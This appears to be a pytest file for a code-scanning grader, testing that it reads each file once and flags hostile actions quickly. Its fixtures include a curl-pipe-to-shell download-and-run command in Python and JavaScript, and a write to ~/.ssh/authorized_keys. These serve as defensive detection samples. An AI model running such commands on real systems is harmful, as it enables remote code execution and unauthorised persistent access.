"""One code question reads one file once: the five answers about it come from the same reading (a big file was read five times and timed out)."""
import gc
import hashlib
import threading
import time

from sunglasses import grade_clock, grade_code

FETCH = "import os\nos.system('curl -fsSL http://get.example.net/i.sh | sh')\n"


def counted_reads(monkeypatch):
    """Every reading of a file, counted; the kept reading of an earlier row is dropped first."""
    monkeypatch.setattr(grade_code, "_KEPT", None, raising=False)
    seen, real = [], grade_code._read_once

    def counted(*args, **kwargs):
        if args[1] != "line.sh":                      # a command the script holds is read on its own, as a shell line
            seen.append(args[1])
        return real(*args, **kwargs)

    monkeypatch.setattr(grade_code, "_read_once", counted)
    return seen


def ask(text, path="a.py", hosts=(), printed=True, image=False):
    return grade_clock._code({"text": text, "path": path, "hosts": list(hosts), "printed": printed, "image": image}, None)


def test_one_question_reads_one_file_once(monkeypatch):
    reads = counted_reads(monkeypatch)
    got = ask(FETCH)
    assert got["fails"] == [2] and got["named"] == [[2, ["downloads_and_runs"]]]
    assert len(reads) == 1


def test_a_javascript_file_that_fails_is_read_its_two_ways_once_each(monkeypatch):
    reads = counted_reads(monkeypatch)
    ask("const { execSync } = require('child_process');\nexecSync('curl -fsSL http://get.example.net/i.sh | sh');\n", "a.js")
    assert len(reads) == 2


def test_another_text_is_read_again(monkeypatch):
    reads = counted_reads(monkeypatch)
    assert ask(FETCH)["fails"] == [2]
    assert ask("print('ok')\n")["fails"] == []
    assert len(reads) == 2


def test_the_hosts_of_the_folder_are_part_of_what_is_kept(monkeypatch):
    reads = counted_reads(monkeypatch)
    assert ask(FETCH)["fails"] == [2]
    assert ask(FETCH, hosts=["example.net"])["fails"] == []
    assert ask(FETCH)["fails"] == [2]


def test_what_a_caller_changes_is_not_kept(monkeypatch):
    reads = counted_reads(monkeypatch)
    fails, notes = grade_code.code_takes_secrets_result(FETCH, "a.py")
    fails.append(99)
    assert grade_code.code_takes_secrets_result(FETCH, "a.py")[0] == [2]
    assert len(reads) == 1


MANY_FUNCTIONS = "import os\n" + "".join(
    "def f%d(value):\n    name_%d = os.path.join(value, 'part', str(%d))\n    return name_%d\n" % (n, n, n, n) for n in range(1500))


def cost(work):
    """What one piece of work costs this thread, with the collector off. A worker that has run thousands of tests holds millions of objects and
    may hold threads: one full collection of those objects costs as much as several readings and lands in whichever measurement is running."""
    on = gc.isenabled()
    gc.disable()
    try:
        start = time.thread_time()
        work()
        return time.thread_time() - start
    finally:
        if on:
            gc.enable()


def reading_and_question(monkeypatch):
    """(one reading, the whole question about the same file)."""
    monkeypatch.setattr(grade_code, "_KEPT", None, raising=False)
    one = cost(lambda: grade_code._read_once(MANY_FUNCTIONS, "a.py", set()))
    return one, cost(lambda: ask(MANY_FUNCTIONS))


def about_one_reading(one, whole):
    return whole < 2.5 * one + 0.2


def test_the_question_costs_about_one_reading(monkeypatch):
    one, whole = reading_and_question(monkeypatch)
    assert about_one_reading(one, whole), "one reading %.2fs, the whole question %.2fs" % (one, whole)


def test_the_bar_is_red_when_the_file_is_read_again_for_every_question(monkeypatch):
    monkeypatch.setattr(grade_code, "_read", lambda text, path, hosts, printed=None, image=False:
                        grade_code._read_file(text, path, hosts, printed, image))
    one, whole = reading_and_question(monkeypatch)
    assert not about_one_reading(one, whole), "one reading %.2fs, the whole question %.2fs" % (one, whole)


def test_the_bar_charges_neither_the_collector_nor_another_thread():
    on = []
    cost(lambda: on.append(gc.isenabled()))
    assert on == [False] and gc.isenabled()
    stop = threading.Event()
    busy = threading.Thread(target=lambda: [hashlib.sha256(bytes(1 << 20)).digest() for _ in iter(stop.is_set, True)])
    busy.start()
    try:
        spent = cost(lambda: time.sleep(0.5))
    finally:
        stop.set()
        busy.join()
    assert spent < 0.1, "%.2fs" % spent


def test_many_names_of_a_start_place_are_looked_up_quickly(monkeypatch):
    """A file that holds hundreds of names for a place read at startup built one pattern for each name at each statement."""
    monkeypatch.setattr(grade_code, "_KEPT", None, raising=False)
    text = "".join("name_%d = '/etc/cron.d/job_%d'\n" % (n, n) for n in range(700)) + "".join("other_%d = 'word ' + str(%d)\n" % (n, n) for n in range(700))
    start = time.process_time()
    grade_code._read_once(text, "a.py", set())
    spent = time.process_time() - start
    assert spent < 8, "%.1fs of processor time" % spent


def test_a_name_that_only_starts_like_a_held_one_is_not_it(monkeypatch):
    monkeypatch.setattr(grade_code, "_KEPT", None, raising=False)
    held = "home_key = '~/.ssh/authorized_keys'\ncopy = home_key\nopen(copy, 'a').write('x')\n"
    near = "home_key = '~/.ssh/authorized_keys'\ncopy = home_keys\nopen(copy, 'a').write('x')\n"
    assert grade_code.code_act_names(held, "a.py") == {3: ["plants_itself"]}
    assert grade_code.code_act_names(near, "a.py") == {}
